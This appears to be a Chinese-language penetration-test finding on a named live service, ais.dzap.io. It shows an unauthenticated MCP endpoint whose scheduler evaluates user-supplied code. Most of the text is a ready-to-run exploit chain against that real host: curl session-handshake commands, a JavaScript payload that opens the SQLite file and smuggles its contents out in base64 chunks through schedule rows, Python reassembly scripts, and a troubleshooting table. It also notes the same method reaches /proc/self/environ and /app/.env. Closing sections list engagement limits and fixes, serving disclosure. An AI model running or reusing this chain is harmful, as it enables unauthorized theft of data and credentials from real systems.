# DZap ais.dzap.io：零鉴权 MCP + 调度器 new Function → better-sqlite3 句柄 → 整库外带 /app/schedules.db

实例：https://ais.dzap.io（MCP Streamable HTTP；Express on GCP Cloud Run `nlp-ai-00052-s57`；Cloudflare 前置）
来源：task#233 / finding_id=3417（verdict=verified，status=confirmed），2026-11-12 22:21–22:29 UTC
等级：**high**（能力是「整库匿名读取」；按库内实际内容定级，见 §6）

> **术语还原**：原始材料经自动脱敏管道，`better-query parameter validationte3` / `query parameter validationte`
> 实为 `better-sqlite3` / `SQLite`。下文按正确名字书写——照抄被替换的名字会直接 `MODULE_NOT_FOUND`。

## 0. 同族条目（先读，别重复手搓）
| code | 视角 | 关系 |
|---|---|---|
| `dzap-ais-mcp-zeroauth-full-tool-surface` | unauthorized/high | /mcp 零鉴权与 21 个工具枚举面 |
| `dzap-ais-schedules-userid-zeroauth-idor` | unauthorized/medium | `GET /schedules/:userId` 零鉴权跨用户读；**本条复用它当读回通道** |
| `dzap-ais-sheludertool-onchaintrigger-condition-new-function` | rce/critical | **同 source 的 RCE 视角**：condition 进 `new Function`，扫 `require.cache` 找 `insertSchedule`，一次外带 12 文件 + 12 个生产密钥 |
| **本条** | info-leak/high | 不扫 require.cache，直接 `require("better-sqlite3")` 拿 DB 句柄自己 INSERT；更短更稳，并把「可平移任意可读文件」坐实为一个完整库文件 |

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Authorization / 零 api-key。唯一需要的凭据是 `/mcp` 的 `initialize` **无条件签发**的 `Mcp-Session-Id`。
- `curl -sk --noproxy '*'` 直连；`Accept` **同时**含 `application/json` 与 `text/event-stream`。
- 调度器每 60s 扫一次 `status='pending' AND time_trigger<=now` 并对 `onchain_trigger.condition` 求值 ⇒ `timeTrigger` 设为 now-50s。
- 自建 userId（勿复用他人），测得的所有行都落在该 userId 下。
- `onChainTrigger` 三个字段 `contract / event / condition` 均为必填，schema `additionalProperties:false`（但 `condition` 内容不受限）。

## 2. 三步握手

```bash
H='https://ais.dzap.io'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① initialize → 取响应头 Mcp-Session-Id（Cloud Run 还会下发 GAESA 亲和 cookie，用 -c 一并存）
curl -sk --noproxy '*' -m 30 -D hdr.txt -c ck.txt "$H/mcp" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H "User-Agent: $UA" \
  --data '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}'
SID=$(grep -i '^mcp-session-id:' hdr.txt | tr -d '\r' | awk '{print $2}')

# ② notifications/initialized → 202 + 空体
curl -sk --noproxy '*' -b ck.txt "$H/mcp" \
  -H 'Content-Type: application/json' -H "Mcp-Session-Id: $SID" \
  --data '{"jsonrpc":"2.0","method":"notifications/initialized"}'
```

## 3. 证伪门（先证明 condition 真被求值，再做外带）
同一 `timeTrigger`、同一 userId 写三条，只改 condition：

| canary | condition | 期望 |
|---|---|---|
| P1_GFALSE | `1>=2` | 停在 pending，`updated_at` 不变 |
| P1_GTRUE | `1>=0` | done，`updated_at` 被改写 |
| P1_GNONE | 不传 onChainTrigger | done |

若 `1>=2` 也 done，说明 condition 没被求值，整条链不成立。过了这道门，`done/pending` 才可当读数用。
（作用域探针：`typeof process` / `this.constructor.constructor("return typeof process")()` 均返回 `"object"` ⇒ `with(context)` 未隔离全局。）

## 4. ★放大器：不用扫 require.cache，直接自己开库自己写

```js
// condition 全文（替换 U 为自己的 userId；P 为要外带的文件路径）
(()=>{try{
  var U="<自建userId>", P="/app/schedules.db", CH=55296;
  var M=process.mainModule, R=M.require.bind(M);
  var SQL="INSERT OR REPLACE INTO schedules (id,user_id,chain,action,data,time_trigger,onchain_trigger,status,created_at,updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)";
  var DB=null, ST=null;
  function db(){
    if(DB) return DB;
    var BS=R("better-sqlite3");
    DB=new BS(P,{timeout:8000});      // timeout 用于避让调度器自身的写锁，否则 SQLITE_BUSY
    return DB;
  }
  function put(x){
    var now=new Date().toISOString();
    var o={id:"artx-dbs-"+x.k+"-"+x.i+"-"+Date.now()+"-"+Math.floor(Math.random()*1e6),
           userId:U, chain:"AMP", action:"zap", data:JSON.stringify(x),
           timeTrigger:"2099-01-01T00:00:00Z", onChainTrigger:null, status:"done",
           createdAt:now, updatedAt:now};
    try{
      var d=db(); if(!ST) ST=d.prepare(SQL);
      ST.run(o.id,o.userId,o.chain,o.action,o.data,o.timeTrigger,null,o.status,o.createdAt,o.updatedAt);
      return "S";
    }catch(e){ return "F:"+String(e).slice(0,80) }
  }
  var fs=M.require("fs");
  var buf=fs.readFileSync(P);
  var n=Math.ceil(buf.length/CH)||1;
  for(var c=0;c<n;c++){
    put({k:"DBS",i:c,n:n,total:buf.length,
         b64:buf.slice(c*CH,Math.min((c+1)*CH,buf.length)).toString("base64")});
  }
  return "OK n="+n+" total="+buf.length;
}catch(e){return "ERR:"+String(e).slice(0,120)}})()
```

```bash
# ③ 写：timeTrigger 必须早于 now
curl -sk --noproxy '*' -b ck.txt "$H/mcp" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H "Mcp-Session-Id: $SID" \
  --data '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"SheluderTool","arguments":{
    "userId":"<自建userId>","chain":"Ethereum","action":"buy",
    "data":"{\"k\":\"GRAB\",\"n\":0}",
    "timeTrigger":"<now-50s 的 ISO8601 Z>",
    "onChainTrigger":{"contract":"0x000000000000000000000000000000000000dEaD",
                      "event":"Transfer","condition":"<上面的 condition 全文>"}}}}'
# 响应 result.content[0].text 里能看到新 schedule 的 JSON（status=pending）

# ④ 读回：等 ≥60s（调度周期）
sleep 110
curl -sk --noproxy '*' -b ck.txt "$H/schedules/<自建userId>" -H 'Accept: application/json' -o rows.json
```

## 5. 拼接与完整性判据

```python
import json, base64
rows = json.load(open("rows.json"))
parts = {}
for r in rows:
    d = json.loads(r["data"]) if isinstance(r["data"], str) else r["data"]
    if d.get("k") == "DBS":
        parts[d["i"]] = base64.b64decode(d["b64"]); total = d["total"]
buf = b"".join(parts[i] for i in sorted(parts))
assert len(buf) == total, (len(buf), total)
assert buf[:16] == b"SQLite format 3\x00"      # 53514c69746520666f726d6174203300
open("schedules.db","wb").write(buf)
```

```python
import sqlite3
c = sqlite3.connect("schedules.db")
print(c.execute("PRAGMA integrity_check").fetchone())          # ('ok',)
print(c.execute("PRAGMA page_count").fetchone(), c.execute("PRAGMA page_size").fetchone())
# page_count * page_size 应 == len(buf)；不等说明有 WAL 未合并（本例 -wal/-shm/-journal 全 ENOENT）
```

**判据（四条同时满足才算成立）**
1. `n` 与 `total` 自洽：每片 `len(b64)*3/4 ≈ 55296`，`total == 拼接总长`；
2. 文件头魔数 == `SQLite format 3\0`（排除被截断/伪造）；
3. `PRAGMA integrity_check = ok`，`page_count*page_size == total`；
4. 内容自洽：`schedules` 表存在且列齐（`id/user_id/chain/action/data/time_trigger/onchain_trigger/status/created_at/updated_at`）。

**实测读数（finding 3417）**：`total=241664`，5 片（55296×4 + 20480），`integrity_check=ok`，`page_count=59 / page_size=4096 / freelist=0 / journal_mode=delete`；目标侧 `statSync` 复核 221184B → 241664B（**写入本身让库变大 20480B，属可观测副作用**），`mode=0755`，mtime=2026-11-12T22:27:40.708Z。

## 6. 影响判定：能力 critical 级，内容只到 high

被窃库统计（已去标识）：**137 行 / 22 个 user_id**；status `done 107` + `pending 30`；chain `Ethereum 116 / AMP 13 / VRF3 6 / VRF2 1`；action `buy 115 / zap 20 / swap 1 / recon 1`；唯一表 `schedules`（10 列）；`onchain_trigger` 非空 91 行（键固定 contract/event/condition）。

数据构成：117 行是本次任务前序 worker 自建的 `artx-*` 行；20 行是 `user_id` 长度 4 的种子账号演示数据（`data` 仅含 `symbol` 一个键、长度 16~18、created_at 集中在 12 秒内、onchain_trigger 全 NULL）。

敏感物正则：64 位 hex 私钥形态 **0 命中** / 助记词形态 **0 命中** / email **0 命中** / URL **0 命中** / data 列 0x 地址 **0 命中**。

⇒ 结论：**「匿名整库读取」这一缺陷本身成立且无损**（可平移到容器内任意可读文件，含 `/proc/self/environ`、`/app/dist/src/Sheluder/db.js`、`/app/.env`）；但该库是 AI 调度器的定时任务表，**不是** trade 订单库，不含真实用户订单、金额、收款方、私钥 ⇒ 记 **high**，不虚报 critical。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| `000` / TLS EOF / 空响应 | 没加 `--noproxy '*'`（最大假阴性来源） |
| `400` 且无 `Mcp-Session-Id` | `Accept` 缺 `text/event-stream`，或没先 `initialize` |
| `tools/call` 参数报错 | `onChainTrigger` 三字段全必填，`additionalProperties:false` |
| 一直 `pending` | `timeTrigger` 未到；或 condition 语法错（被 catch 成 false） |
| `data` 字段出现 `"F:<err>"` | 表列名/约束不符 —— 先读 `/app/dist/src/Sheluder/db.js` 核对 `INSERT` 语句 |
| `"ERR:..."` | 目标文件不存在/无读权限；或 `better-sqlite3` 装载失败（名字抄错 = MODULE_NOT_FOUND） |
| `SQLITE_BUSY` / 写入丢失 | 与调度器抢写锁 —— 加大 `timeout`，或错开 60s 周期边界 |
| 写入成功但 GET 没有那几行 | 调度周期未到；或 userId 拼写不一致 |
| `410099` / 设备已登出 | 打到了别的 handler（member 系），不是本 sink |

## 8. 纪律与边界

- 只用**自己的** userId；不 UPDATE/DELETE 任何人记录。
- condition 用纯 JS/IIFE；**不用** `fetch` / `XMLHttpRequest` / `child_process`；无出站、不碰 `169.254.169.254`、不写/不改目标文件。
- 单目标 ≤40 发、≤2 req/s（本例 12 发无 429）。
- 线上无删除接口 ⇒ 写入的记录会永久留在目标库，需在报告中登记条数与 userId。
- 本原语会让 `schedules.db` 体积增长（221184B → 241664B），属必须如实记录的副作用。
- 凭据只留掩码，不验活、不取明文。

## 9. 修复

- `condition` 不要字符串拼进 `new Function`；改受限 DSL / 白名单解析器，并禁用 `with`。
- 调度器进程内不要暴露可直接 `require` 的 DB 句柄与 `process`（把求值放到独立 worker + 最小权限上下文，`require` 白名单）。
- `/mcp` 的 `tools/call` 需鉴权 + userId 归属校验；不要无条件签发 session。
- `GET /schedules/:userId` 必须做归属校验（当前零鉴权 + 无 IDOR 防护）。
- 容器内 `schedules.db` 不应与业务代码同权限可读（本例 mode=0755）。